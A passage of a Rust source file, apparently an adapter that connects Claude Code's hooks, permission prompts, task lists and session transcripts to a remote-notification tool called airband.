//! The Claude Code adapter. Claude Code runs `airband hook claude-code` from its own hooks (`HOOKS`: the
//! session's start and end, each prompt and stop, its notifications and permission requests, and the tools its
//! row gives a role, before and after they run) with the hook's JSON on standard input.
/// Claude Code's id: its row's, and the harness its agents report under.
pub(crate) const HARNESS: &str = "claude-code";
use crate::adapters::env;
use crate::adapters::hooks::{NOT_TO_LOSE, On, on, text};
use airband_core::agent::{Agent, AgentEvent, Deliver, Event, PermissionAsk};
use serde::Deserialize;
use serde_json::Value;

/// A zero-turn resume failure for this exact native conversation.
pub(crate) fn missing_target(out: &str, id: &str) -> bool {
    if !out.contains("resume_target_not_found") { return false }
    serde_json::from_str::<Value>(out).is_ok_and(|v| {
        v["type"] == "result" && v["is_error"] == true && v["num_turns"] == 0
            && v["session_id"] == id && v["startup_failure_reason"] == "resume_target_not_found"
    })
}

#[test]
fn only_a_matching_zero_turn_missing_target_allows_a_fresh_start() {
    let line = r#"{"type":"result","is_error":true,"num_turns":0,"session_id":"abc","startup_failure_reason":"resume_target_not_found"}"#;
    assert!(missing_target(line, "abc"));
    assert!(!missing_target(line, "xyz"));
    assert!(!missing_target(&line.replace("not_found", "account_changed"), "abc"));
    assert!(!missing_target(&line.replace(":0", ":1"), "abc"));
    assert!(!missing_target(&line.replace("result", "assistant"), "abc"));
}

mod keys;
pub(crate) use keys::Row;
mod commands;
mod history;
mod inbox;
mod moving;
mod sessions;
mod transcript;
pub(crate) mod usage;
use inbox::inbox;
use sessions::*;
pub(crate) use transcript::startup_write;
use transcript::*;

/// The value of the variable the row names for `what`; nothing when the row names none.
fn row_env(what: Row) -> Option<String> {
    Some(crate::adapters::row_says(HARNESS, what)).filter(|name| !name.is_empty()).and_then(|name| env(&name))
}

/// The name he gave this session, if he gave one: with `/rename`, or as the name of its remote control
/// (`/remote-control shop 2`). A title Claude Code made up by itself is not used: those go stale.
fn session_name(hook: &Value) -> Option<String> {
    // Claude Code keeps one small file per running session, by process
    let renamed = row_env(crate::adapters::tools::claude_code::Row::PidEnv)
        .and_then(|pid| record(&claude_home(), &pid))
        .filter(|s| s["sessionId"].as_str() == hook["session_id"].as_str())
        .and_then(|s| named_by_him(&s));
    renamed.or_else(|| remote_control_name(hook["transcript_path"].as_str()?, hook["session_id"].as_str()?))
}

/// The name in a session's record when he gave it. The one place a record's name is read, with [`made_by_it`].
fn named_by_him(record: &Value) -> Option<String> {
    named_as(record, "user")
}

/// The title Claude Code made for a session by itself from what was said in it ("japanese"); never the one it
/// makes of the folder's name and a code ("airband-cf"), which says nothing a number does not.
fn made_by_it(record: &Value) -> Option<String> {
    named_as(record, "auto")
}

fn named_as(record: &Value, source: &str) -> Option<String> {
    (record["nameSource"].as_str() == Some(source)).then(|| record["name"].as_str().map(str::trim).filter(|n| !n.is_empty()).map(String::from)).flatten()
}

/// The title Claude Code made for this session, from its record.
fn made_title(hook: &Value) -> Option<String> {
    row_env(crate::adapters::tools::claude_code::Row::PidEnv)
        .and_then(|pid| record(&claude_home(), &pid))
        .filter(|s| s["sessionId"].as_str() == hook["session_id"].as_str())
        .and_then(|s| made_by_it(&s))
}

/// Who a notification is about: the session, where it works, how to reach it, and the name he gave it.
fn agent_of(hook: &Value) -> Option<Agent> {
    Some(Agent {
        cwd: text(hook, "cwd"),
        name: env(crate::vars::NAME),
        // one the tower holds keeps the name it has (`crate::adapters::as_held`)
        title: session_name(hook),
        pid: row_env(crate::adapters::tools::claude_code::Row::PidEnv).and_then(|p| p.parse().ok()),
        // one the tower started and holds is reached through the input it holds, and no other way (`crate::adapters::as_held`)
        deliver: row_env(crate::adapters::tools::claude_code::Row::InboxEnv).and_then(|s| inbox_path(&s)).map(|path| inbox(path, row_env(crate::adapters::tools::claude_code::Row::InboxTokenEnv), &claude_home())),
        // where its transcript is, so the tower can ask what it is doing without a hook on every step; and the
        // permission mode it runs in, which every hook but SessionStart says, for a take-over to carry on in
        meta: [("transcript", text(hook, "transcript_path")), (MODE, text(hook, "permission_mode")), (airband_core::agent::MADE_TITLE, made_title(hook))].into_iter().filter_map(|(k, v)| Some((k.to_string(), Value::String(v?)))).collect(),
        ..crate::adapters::agent_with(text(hook, "session_id")?, HARNESS)
    })
}

/// The socket a session takes messages on, from what it says in its environment: an address with the row's
/// scheme in front (`uds:/tmp/…` on a Mac and on Linux), or on Windows the name of its pipe by itself, which
/// is how Claude Code says it there (`\\.\pipe\LOCAL\cc-msg-…`). Anything else is no way in.
fn inbox_path(said: &str) -> Option<String> {
    let scheme = crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::InboxScheme);
    match said.strip_prefix(scheme.as_str()) {
        Some(path) => Some(path.to_string()),
        None => (cfg!(windows) && said.starts_with(r"\\.\pipe\")).then(|| said.to_string()),
    }
}

/// Claude Code is about to show a permission prompt (its `PermissionRequest` hook): the request to put to him.
/// What he reads is the thing itself, not a description of it: the command, the file, the address.
pub(crate) fn permission(hook: &Value) -> Option<PermissionAsk> {
    let (tool, input) = crate::adapters::hooks::permission_hook(HOOKS, hook).filter(|_| !headless())?;
    // whole, never cut: what he reads is what will run
    let row = crate::adapters::words::tool_use(HARNESS, tool);
    // a call its row has no words for is said in the core's words for the call, and carried typed for a radio to
    // draw as itself: a tool from a server named as Claude Code names one, by its row's mark
    let call = crate::adapters::leave::call(tool, input, &crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::ServerTool));
    let what = crate::adapters::leave::what(HARNESS, tool, input, Some(call.asks()))?;
    // Its tool for asking him something is not a thing to allow: it is a question, put to him as one. One
    // question comes with the answers it offered. Several are this request all together; each is then put to him
    // on its own with its own answers (`questions`, `adapters::ask_each`).
    let question = (row["role"].as_str() == Some("question")).then(|| crate::adapters::leave::together(&asked(input))).flatten();
    // one too long to put in front of him whole is not asked on the phone: Claude Code asks at its keyboard
    let call = question.is_none().then(|| crate::adapters::leave::unworded(HARNESS, tool, call)).flatten();
    let ask = crate::adapters::leave::ask(agent_of(hook)?, tool, what, input, crate::adapters::leave::Rest::AtKeyboard, question, call)?;
    // where the prompt is seen settled at the keyboard, or by Claude Code itself
    Some(PermissionAsk { settled_in: call_record(hook), always: always(&hook["permission_suggestions"]), ..ask })
}

/// What Claude Code offers to allow from now on with this request (its `permission_suggestions`, the rules its
/// own "don't ask again" answer would keep), in words that finish "Always allow …". Nothing when it offers none,
/// or one these words cannot say.
fn always(offers: &Value) -> Option<String> {
    let said: Option<Vec<String>> = offers.as_array()?.iter().map(|o| {
        let what = match o["type"].as_str()? {
            "addRules" if o["behavior"] == "allow" => {
                let rules: Option<Vec<String>> = o["rules"].as_array()?.iter().map(|r| {
                    let tool = r["toolName"].as_str()?;
                    Some(match r["ruleContent"].as_str().filter(|c| !c.is_empty()) {
                        Some(content) => format!("`{tool}({content})`"),
                        None => format!("every {tool} call"),
                    })
                }).collect();
                rules.filter(|r| !r.is_empty())?.join(", ")
            }
            "addDirectories" => {
                let dirs: Option<Vec<String>> = o["directories"].as_array()?.iter().map(|d| d.as_str().map(|d| format!("`{d}`"))).collect();
                format!("access to {}", dirs.filter(|d| !d.is_empty())?.join(", "))
            }
            "setMode" if o["mode"] == "acceptEdits" => "edits without asking".to_string(),
            _ => return None,
        };
        let place = match o["destination"].as_str()? {
            "session" | "cliArg" => "for the rest of this session",
            "localSettings" | "projectSettings" => "in this project",
            "userSettings" => "in every project",
            _ => return None,
        };
        Some(format!("{what} {place}"))
    }).collect();
    said.filter(|s| !s.is_empty()).map(|s| s.join("; "))
}

/// The questions its agent asks him in one prompt (`AskUserQuestion`), each with the answers it offered: what
/// `adapters::ask_each` puts to him one at a time. None for any other request.
pub(crate) fn questions(hook: &Value) -> Vec<airband_core::agent::Asked> {
    let Some((tool, input)) = crate::adapters::hooks::permission_hook(HOOKS, hook) else { return Vec::new() };
    if crate::adapters::words::tool_use(HARNESS, tool)["role"].as_str() != Some("question") {
        return Vec::new();
    }
    asked(input)
}

/// The questions in its tool's input for asking him something, in its order: each one's words, and the labels of
/// the answers it offered. One with no words is no question.
fn asked(input: &Value) -> Vec<airband_core::agent::Asked> {
    input["questions"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|q| {
            let text = q["question"].as_str().map(str::trim).filter(|t| !t.is_empty())?.to_string();
            let choices = q["options"].as_array().into_iter().flatten().filter_map(|o| o["label"].as_str()).map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect();
            // `multiSelect: true` lets him pick several (its own screen gives them back comma-separated)
            Some(airband_core::agent::Asked { text, choices, multiple: q["multiSelect"].as_bool() == Some(true) })
        })
        .collect()
}

/// Where Claude Code writes down how the call a PermissionRequest hook is for comes out: the transcript of the
/// agent that made the call, the main one or a subagent's of its own. Nothing when there is no transcript, or a
/// subagent's id that is no file's name.
fn call_record(hook: &Value) -> Option<airband_core::agent::CallRecord> {
    let (tool, input) = crate::adapters::hooks::permission_hook(HOOKS, hook)?;
    let main = std::path::PathBuf::from(text(hook, "transcript_path")?);
    let path = match text(hook, "agent_id") {
        Some(agent) if file_safe(&agent) => main.with_extension("").join(crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::SubagentTranscript).replace("{agent}", &agent)),
        Some(_) => return None,
        None => main,
    };
    Some(airband_core::agent::CallRecord { record: path.display().to_string(), tool: tool.to_string(), input: input.clone() })
}

/// Who decided a call Claude Code asked leave for, as the transcript line with its result says
/// (`permissionDecision`).
#[derive(serde::Deserialize)]
struct Decided {
    decision: Option<Verdict>,
    source: Option<DecidedBy>,
}
#[derive(serde::Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
enum Verdict {
    Reject,
    #[serde(other)]
    Other,
}
#[derive(serde::Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
enum DecidedBy {
    /// By its own rules, nobody's answer: what it writes when it blocks a request at the end of its countdown.
    Config,
    #[serde(other)]
    Other,
}

/// How the call was settled, from the transcript line that holds its result.
fn settled_how(line: &Value) -> crate::adapters::Settled {
    match Decided::deserialize(&line["permissionDecision"]) {
        Ok(Decided { decision: Some(Verdict::Reject), source: Some(DecidedBy::Config) }) => crate::adapters::Settled::RefusedByTool,
        _ => crate::adapters::Settled::There,
    }
}

/// Is the prompt a request is for still waiting? Claude Code shows its own prompt while the hook waits, and
/// settles it there: answered at its keyboard, or refused by Claude Code itself (it blocks a request once its
/// countdown is up, and ends the hook that was asking with no word). Either way it writes the call's result into
/// the transcript of the agent that made the call, saying who decided it. Once a result for the call is written,
/// the prompt is over. Watched by the tower, so how the hook ended does not matter.
///
/// The record does not say which call it is (the hook's input has no call id), only the tool and its input. At
/// the first look it is the one call with this tool and input that has no result yet; when there is none, it is
/// the next such call written (the call is written about when the hook starts, sometimes just after). When two
/// are open with the same tool and input, which one is asked about cannot be known: then nothing is watched,
/// and the request stands until he answers or its time runs out.
fn settled(record: &airband_core::agent::CallRecord) -> crate::adapters::Watch {
    let path = std::path::PathBuf::from(&record.record);
    let (tool, input) = (record.tool.clone(), record.input.clone());
    let mut seen = Calls::default();
    Box::new(move || {
        if seen.unknowable {
            return None;
        }
        // the first look reads only the end: a call that is waiting on him now was made last
        let from = if seen.looked { seen.read } else { airband_io::files::metadata(&path).map_or(0, |m| m.len().saturating_sub(FIRST_LOOK)) };
        let (lines, end) = transcript_from(&path, from, !seen.looked && from > 0);
        if !seen.looked && from > 0 && end == from {
            // not one whole line in the end of it yet: looked at again from its end next time
            return None;
        }
        for line in &lines {
            for c in line["message"]["content"].as_array().into_iter().flatten() {
                let id = || c["id"].as_str().map(String::from);
                match c["type"].as_str() {
                    Some("tool_use") if c["name"] == tool.as_str() && c["input"] == input => {
                        if seen.looked && seen.call.is_none() {
                            seen.call = id();
                        }
                        seen.open.extend(id());
                    }
                    Some("tool_result") => {
                        if seen.call.as_deref().is_some_and(|call| c["tool_use_id"] == call) {
                            return Some(settled_how(line));
                        }
                        seen.open.retain(|open| c["tool_use_id"] != open.as_str());
                    }
                    _ => {}
                }
            }
        }
        if !seen.looked {
            seen.looked = true;
            match seen.open.as_slice() {
                [] => {}
                [one] => seen.call = Some(one.clone()),
                _ => {
                    seen.unknowable = true;
                    return None;
                }
            }
        }
        seen.read = end;
        None
    })
}

/// How much of the end of a transcript the first look reads.
const FIRST_LOOK: u64 = 1 << 20;

/// What has been read of a transcript while a prompt waits.
#[derive(Default)]
struct Calls {
    /// How far it has been read: always to the end of a whole line.
    read: u64,
    /// The first look is over.
    looked: bool,
    /// Calls with this tool and input that have no result yet.
    open: Vec<String>,
    /// The call the prompt is for, once it is known.
    call: Option<String>,
    /// More than one call could be the one asked about.
    unknowable: bool,
}

/// A transcript's whole lines from byte `from` on, each as JSON, and where the last whole line ended
/// (`lines::whole_lines`). `mid_line` says `from` may be in the middle of a line.
fn transcript_from(path: &std::path::Path, from: u64, mid_line: bool) -> (Vec<Value>, u64) {
    let mut lines = Vec::new();
    let start = if mid_line { crate::adapters::lines::From::Anywhere } else { crate::adapters::lines::From::LineStart };
    let at = crate::adapters::lines::whole_lines(path, from, u64::MAX, start, |line| lines.extend(serde_json::from_slice::<Value>(line).ok())).unwrap_or(from);
    (lines, at)
}

/// Which part of Claude Code's this tool call is, as its row has it.
fn role(hook: &Value) -> Option<String> {
    crate::adapters::words::tool_use(HARNESS, hook["tool_name"].as_str()?)["role"].as_str().map(String::from)
}
/// Is this tool call Claude Code starting a subagent?
fn is_subagent(hook: &Value) -> bool {
    role(hook).as_deref() == Some("subagent")
}

/// The files Claude Code's own tool for handing him a file was given: its `files` field, a list of paths.
/// Whether one is a picture is found out from the file itself, when the tower makes its copy.
/// A path relative to no folder (the hook said none) is left out, and said: it is never looked for in whatever
/// folder this hook happens to run in.
fn files_sent(hook: &Value) -> Vec<String> {
    let cwd = hook["cwd"].as_str().filter(|c| !c.is_empty());
    hook["tool_input"]["files"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .filter_map(|s| {
            let path = std::path::Path::new(s);
            match (path.is_absolute(), cwd) {
                (true, _) => Some(path.to_path_buf()),
                (false, Some(cwd)) => Some(std::path::Path::new(cwd).join(path)),
                (false, None) => {
                    eprintln!("airband: a file it handed over is named from its folder, and the hook did not say which folder that is; it was left out");
                    None
                }
            }
        })
        .filter(|path| path.is_file())
        .map(|path| path.display().to_string())
        .collect()
}

/// Where an agent's permission mode is kept among what it reports (`Agent::meta`), as its last hook said it.
const MODE: &str = "permission_mode";

/// The permission mode a session runs in: as its last hook said, or, before any hook has said, as its
/// transcript last wrote it down (a `permission-mode` record).
fn mode(agent: &Agent) -> Option<String> {
    agent.meta.get(MODE).and_then(Value::as_str).map(str::to_string).or_else(|| transcript::mode_written(agent))
}

/// What a session runs with, as Claude Code's own records say: its model and effort from its transcript's
/// latest answer, and its permission mode from its last hook or its transcript. Carried on with exactly these
/// when it is taken over: `-p --resume` brings none of them back by itself.
fn ran(agent: &Agent) -> crate::adapters::Ran {
    let (model, effort) = transcript::engine_written(agent);
    crate::adapters::Ran { model, effort, mode: mode(agent).map_or(crate::adapters::Said::Unsaid, crate::adapters::Said::Is) }
}

/// What one of Claude Code's hooks (`HOOKS`) reports.
pub(crate) fn events(hook: &Value) -> Vec<AgentEvent> {
    if headless() {
        return Vec::new();
    }
    let kind = crate::adapters::hooks::which(HOOKS, crate::adapters::hooks::named(hook));
    let events = crate::adapters::hooks::session_events(HOOKS, hook).unwrap_or_else(|| match kind {
        // the notice that it has been idle only repeats the Stop that came just before it. Claude Code says
        // which kind a notice is; none is told from its wording. One for a permission prompt follows the
        // PermissionRequest hook, which has put the request to him already when there was someone to ask.
        // Only the kinds that ask him for something are passed on; the rest are Claude Code telling itself how it
        // is getting on (it is using the computer, it signed in, a helper finished, a dialog closed) and nothing
        // for him to answer. A kind it adds later is not passed on until it is listed here.
        Some(Hook::Notification) => match (text(hook, "message"), hook["notification_type"].as_str()) {
            (Some(message), Some("permission_prompt" | "worker_permission_prompt")) => vec![Event::Notice { text: message, leave: true }],
            (Some(message), Some("agent_needs_input" | "auth_storage_failure")) => vec![Event::Notice { text: message, leave: false }],
            _ => Vec::new(),
        },
        // it is handing part of the work to a subagent
        Some(at @ (Hook::PreToolUse | Hook::PostToolUse)) if is_subagent(hook) => vec![Event::Subagent { done: at == Hook::PostToolUse, what: hook["tool_input"]["description"].as_str().unwrap_or("").to_string() }],
        // it sent him a file
        Some(Hook::PostToolUse) if role(hook).as_deref() == Some("files") => files_sent(hook).into_iter().map(|path| Event::Picture { path, shown: true }).collect(),
        // it published a page: the tool's own answer says where it is and what it is called
        Some(Hook::PostToolUse) if role(hook).as_deref() == Some("artifact") => made_artifact(hook).into_iter().collect(),
        // its task list changed
        Some(Hook::PostToolUse) => tasks(hook).map(|change| Event::Tasks { change }).into_iter().collect(),
        // a turn an error ended sends this and no Stop; what went wrong is his to know
        Some(Hook::StopFailure) => vec![stop_failure(hook)],
        // a turn stopped part way sends this and no Stop
        Some(Hook::Interrupt) => vec![Event::Stopped { why: None, ended: Some(airband_core::agent::TurnEnded::Interrupted), failure: None, resets: None }],
        // a helper finished: how many are still running in the background, the one that finished left out
        Some(Hook::SubagentStop) => helpers(hook, hook["agent_id"].as_str()).map(|running| Event::Helpers { running }).into_iter().collect(),
        _ => Vec::new(),
    });
    // a turn that ends with helpers of its own still running in the background is still at work
    let events = match kind {
        Some(Hook::Stop) => events.into_iter()
            .filter(|e| !matches!(e, Event::Said { text, .. } if text.trim().trim_end_matches('.') == "No response requested"
                && agent_of(hook).is_some_and(|agent| transcript::placeholder(&agent))))
            .map(|event| by_its_record(event, hook)).chain(helpers(hook, None).map(|running| Event::Helpers { running })).collect(),
        _ => events,
    };
    // what its turn made that Claude Code wrote down itself comes first, so it goes with what the turn said
    let made = if matches!(kind, Some(Hook::Stop | Hook::SessionStart)) { pull_requests(hook) } else { Vec::new() };
    crate::adapters::hooks::from_agent(agent_of(hook), made.into_iter().chain(events).collect())
}

/// A turn an error ended: why, by the code Claude Code gives it (`error`, read by its row's `failures`), and in its
/// own words: those its transcript shows him for it, else the hook's copy of them (`last_assistant_message`), else
/// its details (`error_details`), with when its usage limit resets read out of them by its row (`failure_words`).
/// Any can be missing, and he is told all the same.
fn stop_failure(hook: &Value) -> Event {
    let written = agent_of(hook).map(|agent| transcript::failed(&agent)).unwrap_or_default();
    let failure = text(hook, "error").and_then(|code| crate::adapters::failure(HARNESS, &code)).or(written.failure);
    let told = match written.words {
        Some(_) => written,
        None => crate::adapters::Failed::read(HARNESS, None, text(hook, "last_assistant_message").or_else(|| text(hook, "error_details"))),
    };
    #[cfg(not(test))]
    if failure == Some(airband_core::failure::Failure::UsageLimit) {
        let resets_secs = match told.resets {
            Some(airband_core::failure::Resets::At(secs)) => Some(secs),
            _ => None,
        };
        usage::record_limit_hit(resets_secs);
    }
    Event::Stopped { why: told.words, ended: Some(airband_core::agent::TurnEnded::Failed), failure, resets: told.resets }
}

/// What a turn said, with the id its transcript has for that answer. Claude Code's Stop names no turn, and the
/// tower may have read the same answer from the transcript already, when this hook was slow to reach it: by the
/// id the tower takes it once. Left as it is when the transcript does not end with that answer yet.
fn by_its_record(event: Event, hook: &Value) -> Event {
    match event {
        Event::Said { text, kind, turn: None } => Event::Said { text, kind, turn: agent_of(hook).and_then(|agent| transcript::closing(&agent)).and_then(|closing| closing.turn) },
        other => other,
    }
}

/// How many of the session's helpers are still running in the background, of the kinds its row says end by
/// themselves (`helper_tasks`: a helper agent, a workflow; never a shell or a watcher, which can run for as long as
/// the session): from the hook's `background_tasks`, the one named `finished` left out. Nothing from a Claude Code
/// that does not say.
fn helpers(hook: &Value, finished: Option<&str>) -> Option<u32> {
    let kinds = crate::adapters::tool_row(HARNESS).and_then(|t| t.said(crate::adapters::tools::claude_code::Row::HelperTasks)).and_then(Value::as_array).cloned().unwrap_or_default();
    let running = hook["background_tasks"].as_array()?.iter().filter(|t| kinds.contains(&t["type"]) && (finished.is_none() || t["id"].as_str() != finished)).count();
    Some(u32::try_from(running).unwrap_or(u32::MAX))
}

/// Where a task stands, in Claude Code's own words for it.
#[derive(Deserialize, Clone, Copy, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
enum ItsStatus {
    Pending,
    InProgress,
    Completed,
    Deleted,
}

impl ItsStatus {
    /// As airband has it; nothing for one taken off the list.
    fn status(self) -> Option<airband_core::agent::TaskStatus> {
        use airband_core::agent::TaskStatus;
        match self {
            ItsStatus::Pending => Some(TaskStatus::Todo),
            ItsStatus::InProgress => Some(TaskStatus::Active),
            ItsStatus::Completed => Some(TaskStatus::Done),
            ItsStatus::Deleted => None,
        }
    }
}

/// How its task list changed, from one of its task tools that has just run (their parts are in its row):
/// one task made (the tool's answer gives its id), one changed or deleted (only when the answer says it was),
/// the whole list as it was listed, or the whole of the older to-do list it writes at once. Nothing for any
/// other tool, or a call whose input or answer is not of the tool's shape.
fn tasks(hook: &Value) -> Option<airband_core::agent::TaskChange> {
    use airband_core::agent::{Task, TaskChange};
    #[derive(Deserialize)]
    struct Made {
        task: Listed,
    }
    #[derive(Deserialize)]
    struct Listed {
        id: String,
        subject: String,
        #[serde(default)]
        status: Option<ItsStatus>,
    }
    #[derive(Deserialize)]
    #[serde(rename_all = "camelCase")]
    struct Change {
        task_id: String,
        #[serde(default)]
        subject: Option<String>,
        #[serde(default)]
        status: Option<ItsStatus>,
    }
    #[derive(Deserialize)]
    struct Done {
        success: bool,
    }
    #[derive(Deserialize)]
    struct List {
        tasks: Vec<Listed>,
    }
    #[derive(Deserialize)]
    struct Todos {
        todos: Vec<Todo>,
    }
    #[derive(Deserialize)]
    struct Todo {
        content: String,
        status: ItsStatus,
    }
    let as_task = |t: Listed| Some(Task { id: t.id, title: t.subject, status: t.status.unwrap_or(ItsStatus::Pending).status()? });
    let (input, answer) = (&hook["tool_input"], &hook["tool_response"]);
    let change = match role(hook)?.as_str() {
        "task-new" => TaskChange::Added { task: as_task(Made::deserialize(answer).ok()?.task)? },
        "task-change" => {
            Done::deserialize(answer).ok().filter(|d| d.success)?;
            let change = Change::deserialize(input).ok()?;
            match change.status {
                Some(ItsStatus::Deleted) => TaskChange::Removed { id: change.task_id },
                status => TaskChange::Changed { id: change.task_id, title: change.subject, status: status.and_then(ItsStatus::status) },
            }
        }
        "task-list" => TaskChange::All { tasks: List::deserialize(answer).ok()?.tasks.into_iter().filter_map(as_task).collect() },
        // the older to-do list is written whole each time, with no ids: each is known by where it is
        "todo-list" => TaskChange::All { tasks: Todos::deserialize(input).ok()?.todos.into_iter().enumerate().filter_map(|(at, t)| Some(Task { id: (at + 1).to_string(), title: t.content, status: t.status.status()? })).collect() },
        _ => return None,
    };
    // a change that changes neither its title nor where it stands (its owner, what it waits on) is none of his
    (!matches!(change, TaskChange::Changed { title: None, status: None, .. })).then_some(change)
}

/// The page the Artifact tool just published, from the tool's own answer. The tool says which of its actions
/// it was asked for (publishing is the one it does when none is named); reading a page, listing them or
/// adding a file to one publishes nothing.
fn made_artifact(hook: &Value) -> Option<Event> {
    let asked = &hook["tool_input"];
    if !matches!(asked["action"].as_str(), None | Some("publish")) || asked["asset"].as_bool() == Some(true) {
        return None;
    }
    let answer = &hook["tool_response"];
    let address = answer["url"].as_str().filter(|a| airband_core::links::secure(a))?;
    let title = answer["title"].as_str().map(str::trim).filter(|t| !t.is_empty()).map(String::from);
    Some(Event::Made { address: address.to_string(), title, kind: Some(crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::ArtifactLink)) })
}

/// Is this a script calling `claude -p`? Those have nobody waiting on them, unless he asked to hear them or the
/// tower runs it.
fn headless() -> bool {
    row_env(crate::adapters::tools::claude_code::Row::EntryEnv) == Some(crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::HeadlessEntry)) && crate::adapters::stand_in("AIRBAND_INCLUDE_HEADLESS").is_none() && !crate::adapters::held()
}

/// A session id that can name a file: nothing in it may leave the folder.
fn file_safe(session: &str) -> bool {
    !session.is_empty() && session.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
}

// ---- setting Claude Code up to report: its hooks, in its own settings file ----

/// Where its user-level list of MCP servers is (`~/.claude.json`, or the one in its moved folder), when Claude
/// Code is on this computer.
fn mcp_folder() -> Option<std::path::PathBuf> {
    claude_home().is_dir().then(|| crate::adapters::moved_home(HARNESS).unwrap_or_else(crate::config::home))
}

/// Where Claude Code keeps its settings, sessions and transcripts, as its row has it.
fn claude_home() -> std::path::PathBuf {
    crate::adapters::tool_home(HARNESS)
}

/// The Claude Code tools worth hearing about once they have run, by its row: the one that hands him a file,
/// the one that publishes a page, the one that runs a subagent, and the ones that keep its task list.
fn after_tools() -> String {
    crate::adapters::words::with_role(HARNESS, &["files", "artifact", "subagent", "task-new", "task-change", "task-list", "todo-list"]).join("|")
}
/// The ones worth hearing about as they start: a subagent.
fn before_tools() -> String {
    crate::adapters::words::with_role(HARNESS, &["subagent"]).join("|")
}
/// Permission is asked on the radio first. The time allowed is long because he is the one being waited for; the
/// tower says how long to wait and the hook gives up by itself well before this. The hooks whose loss costs him
/// something are allowed longer than the rest ([`NOT_TO_LOSE`]): what a turn said, why it failed, that he stopped
/// it (nothing else ends that turn for the tower), and that Claude Code wants him at its keyboard. The others
/// are made up for by the next one, or by the transcript.
/// How long, in seconds, the tool is let run its permission hook: as long as he is given to answer on his phone
/// when his settings do not say. The hook stops waiting a little before ([`crate::adapters::Permission::runs_for`]).
const PERMISSION_HOOK_RUNS: u64 = 900;
static HOOKS: &[(Hook, On)] = &[
    (Hook::SessionStart, on("SessionStart", 5)),
    (Hook::Stop, on("Stop", NOT_TO_LOSE)),
    (Hook::Notification, on("Notification", NOT_TO_LOSE)),
    (Hook::UserPromptSubmit, on("UserPromptSubmit", 5)),
    (Hook::SessionEnd, on("SessionEnd", 5)),
    (Hook::StopFailure, on("StopFailure", NOT_TO_LOSE)),
    (Hook::Interrupt, on("Interrupt", NOT_TO_LOSE)),
    (Hook::SubagentStop, on("SubagentStop", 5)),
    (Hook::PostToolUse, On { event: "PostToolUse", timeout: 5, only: Some(after_tools) }),
    (Hook::PreToolUse, On { event: "PreToolUse", timeout: 5, only: Some(before_tools) }),
    (Hook::PermissionRequest, on("PermissionRequest", PERMISSION_HOOK_RUNS as u32)),
];

/// Claude Code's hook events, as this adapter reads them; their names are in `HOOKS`.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Hook {
    SessionStart,
    Stop,
    Notification,
    UserPromptSubmit,
    SessionEnd,
    PostToolUse,
    PreToolUse,
    PermissionRequest,
    /// A turn an error ended (in place of `Stop`): `error` says which kind, `error_details` in its own words.
    StopFailure,
    /// A turn he, or something acting for him, stopped part way (Esc): no `Stop` follows.
    Interrupt,
    /// One of its helpers finished, one running in the background among them.
    SubagentStop,
}

impl crate::adapters::hooks::Kind for Hook {
    fn common(self) -> Option<crate::adapters::hooks::Common> {
        use crate::adapters::hooks::Common;
        match self {
            Hook::SessionStart => Some(Common::Start),
            Hook::UserPromptSubmit => Some(Common::Prompt),
            Hook::Stop => Some(Common::Stop),
            Hook::SessionEnd => Some(Common::End),
            Hook::PermissionRequest => Some(Common::Permission),
            Hook::Notification | Hook::PostToolUse | Hook::PreToolUse | Hook::StopFailure | Hook::Interrupt | Hook::SubagentStop => None,
        }
    }
}


fn account_resume(launcher: &str, argv: &[String], session: &str) -> Option<&'static str> {
    // The terminal has its own account chooser. Only the built-in print
    // launcher can take this option, with the original id, never a fork.
    // A provider or key selected in the environment can take precedence
    // over the saved account. In that case its local id proves nothing.
    let override_login = ["ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN", "CLAUDE_CODE_OAUTH_TOKEN", "ANTHROPIC_BASE_URL",
        "CLAUDE_CODE_USE_BEDROCK", "CLAUDE_CODE_USE_VERTEX", "CLAUDE_CODE_USE_FOUNDRY"].iter().any(|name| env(name).is_some());
    (!override_login && launcher == "claude-held" && argv.first()?.as_str() == "claude"
        && argv.get(1)?.as_str() == "-p"
        && argv.ends_with(&["--resume".to_string(), session.to_string()])
        && !argv.iter().any(|a| matches!(a.as_str(), "--fork-session" | "--allow-account-switch")))
        .then_some("--allow-account-switch")
}

/// What Claude Code can do: report through hooks, put its permission prompts to him and see them settled at
/// its keyboard, list its open sessions and take his words on their sockets, keep a transcript of each, switch
/// between logins, and move a session to another of his computers.
pub(crate) static ADAPTER: crate::adapters::Harness = crate::adapters::Harness {
    account_resume: Some(account_resume),
    history: Some(&history::HISTORY),
    hooks: Some(&crate::adapters::Hooked { file: hooks_file, events, trusted: false, quiet: None, permission: Some(&crate::adapters::Permission { ask: permission, questions: Some(questions), settled: Some(settled), runs_for: PERMISSION_HOOK_RUNS }), mcp_claim: None }),
    sessions: Some(&crate::adapters::Sessions { open: |_| open_in(&claude_home(), &running), worked: || worked_in(&claude_home()) }),
    socket: Some(&inbox::WAY),
    glance: Some(glance),
    prompts: Some(told),
    record: Some(&crate::adapters::Record { touched, steps, turn, closing, heard, failed }),
    ran: Some(ran),
    moves: Some(&crate::adapters::Moves { files: moving::files, place: moving::place }),
    commands: Some(|agent, _listed| commands::commands(agent)),
    mcp: Some(mcp_folder),
    advice: Some(advice),
    row: <Row as airband_core::catalog::Key>::NAMES,
    ..crate::adapters::Harness::named(HARNESS)
};

/// A version as Claude Code writes it ("2.1.335"), its numbers in order; nothing for anything else. Only the
/// first word is read: it writes its name after (`2.1.335 (Claude Code)`).
fn version(said: &str) -> Option<Vec<u32>> {
    said.split_whitespace().next()?.split('.').map(|n| n.parse().ok()).collect()
}

/// Where a test says which Claude Code is here.
#[cfg(test)]
const TEST_VERSION: &str = "AIRBAND_TEST_CLAUDE_CODE_VERSION";

/// The version of the Claude Code here, as it says it (`--version`), asked once.
